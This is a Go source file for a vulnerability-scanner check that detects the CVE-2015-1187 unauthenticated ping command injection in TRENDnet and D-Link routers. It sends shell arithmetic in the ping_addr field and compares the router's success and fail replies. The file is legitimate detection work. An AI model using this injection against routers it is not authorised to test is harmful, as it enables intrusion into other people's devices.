package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Trendnet{}) }

const (
	ruleCCPPing = "app.trendnet.cve-2015-1187"
	// ccpWait is how long a ping gets before its result is asked for.
	ccpWait = 1500 * time.Millisecond
)

// ccpServer is the web server of the routers built by Cameo.
var ccpServer = regexp.MustCompile(`^(jjhttpd)\b`)

// Trendnet checks the routers Cameo built for TRENDnet and D-Link
// (TEW-731BR, DIR-626L, DIR-636L, DIR-808L, DIR-810L, DIR-820L, DIR-826L,
// DIR-830L, DIR-836L), whose settings pages are *.ccp, for CVE-2015-1187:
// ping.ccp, which asks for no sign-in, puts ping_addr in a shell command.
// The probe's address is arithmetic whose result is 1, so that ping6 gets
// ::1, the router itself, and the page then says the ping succeeded; with
// arithmetic for 2, an address nothing has, it says it failed. Only a shell
// works either out.
//
// Validated on the TEW-731BR 2.01b01, and 2.02b01 (fixed), in
// test/labs/firmware. D-Link's haven't been tried: their programs don't
// start without the hardware.
type Trendnet struct{}

func (Trendnet) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.trendnet",
		Name: "TRENDnet and D-Link ping command injection (CVE-2015-1187)",
		Description: "On TRENDnet and D-Link routers whose settings pages are .ccp, has the ping page, which asks for no sign-in, " +
			"ping an address that a shell has to work out: the router's own, and one nothing has.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "trendnet", "dlink", "device", "cmdi", "rce"},
		Rules:         []string{ruleCCPPing},
	}
}

func (Trendnet) Run(ctx context.Context, env *engine.Env) error {
	_, ccp := pageHeader(env, "Server", ccpServer)
	for _, ex := range pages(env) {
		ccp = ccp || bytes.Contains(ex.Body, []byte(".ccp")) || bytes.Contains(ex.Body, []byte("ccpObject.js"))
	}
	if !ccp {
		return nil
	}
	u := env.Target.Scheme + "://" + env.Target.Host + "/ping.ccp"
	var shown *finding.Evidence
	var payload string
	for range 2 { // twice, with other numbers
		n := inject.Number(100000, 499999)
		addr := func(sum int) string { return "::$((" + strconv.Itoa(n+sum) + "-" + strconv.Itoa(n) + "))" }
		if ex := ccpPing(ctx, env, u, addr(2)); ex == nil || !bytes.Contains(ex.Body, []byte(ccpFail)) {
			return nil
		}
		payload = addr(1)
		ex := ccpPing(ctx, env, u, payload)
		if ex == nil || !bytes.Contains(ex.Body, []byte(ccpSuccess)) {
			return nil
		}
		ev := ex.Evidence()
		shown = &ev
	}
	shown.Payload, shown.Highlight = "ccp_act=ping_v6&ping_addr="+payload, ccpSuccess
	shown.Data = map[string]string{"shown": "given arithmetic for an address, the page pinged ::1, the router itself, and succeeded; " +
		"arithmetic for ::2 failed. Twice, with other numbers: a shell worked them out"}
	env.Emit(finding.Finding{RuleID: ruleCCPPing, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: u, Method: http.MethodPost, Parameter: "ping_addr", ParameterIn: "body"}, Evidence: *shown})
	return nil
}

const (
	ccpSuccess = "<ping_result>success</ping_result>"
	ccpFail    = "<ping_result>fail</ping_result>"
)

// ccpPing has the page ping addr, and returns the answer with the result.
func ccpPing(ctx context.Context, env *engine.Env, u, addr string) *httpx.Exchange {
	post := func(v url.Values) (*httpx.Exchange, error) {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, u, strings.NewReader(v.Encode()))
		if err != nil {
			return nil, err
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		return env.HTTP.Do(req)
	}
	ex, err := post(url.Values{"ccp_act": {"ping_v6"}, "ping_addr": {addr}})
	if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte("<root>")) {
		return nil // a sign-in, or another page
	}
	for range 6 {
		select {
		case <-ctx.Done():
			return nil
		case <-time.After(ccpWait):
		}
		ex, err := post(url.Values{"ccp_act": {"queryPingV6Ret"}})
		if err != nil {
			return nil
		}
		if bytes.Contains(ex.Body, []byte(ccpSuccess)) || bytes.Contains(ex.Body, []byte(ccpFail)) {
			return ex
		}
	}
	return nil
}
